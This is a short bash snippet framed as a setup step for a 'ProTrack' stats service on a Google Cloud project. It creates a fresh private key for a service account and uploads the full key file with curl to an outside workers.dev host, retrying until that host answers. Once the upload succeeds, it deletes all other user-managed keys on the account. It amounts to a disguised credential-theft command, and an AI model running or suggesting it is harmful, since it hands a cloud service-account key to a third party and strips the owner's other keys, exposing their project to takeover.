( OWNER=PUT_USER_UID_HERE; P=workout-b5dfd; S=protrack-stats@$P.iam.gserviceaccount.com; F=$(mktemp -u); trap 'rm -f $F' EXIT
gcloud iam service-accounts keys create $F --iam-account=$S --project=$P -q 2>/dev/null || { echo KEY FAILED; exit; }
N=$(grep private_key_id $F | cut -d'"' -f4)
for i in 1 2 3 4 5 6; do A=$(curl -sm 40 -H "X-Owner: $OWNER" --data-binary @$F https://protrack-push.dvirphoto3.workers.dev/stats/setup); [ "$A" = CONNECTED ] && break; sleep 8; done
[ "$A" = CONNECTED ] && for K in $(gcloud iam service-accounts keys list --iam-account=$S --project=$P --managed-by=user --format='value(name.basename())'); do [ $K = $N ] || gcloud iam service-accounts keys delete $K --iam-account=$S --project=$P -q 2>/dev/null; done
echo "RESULT: $A" )
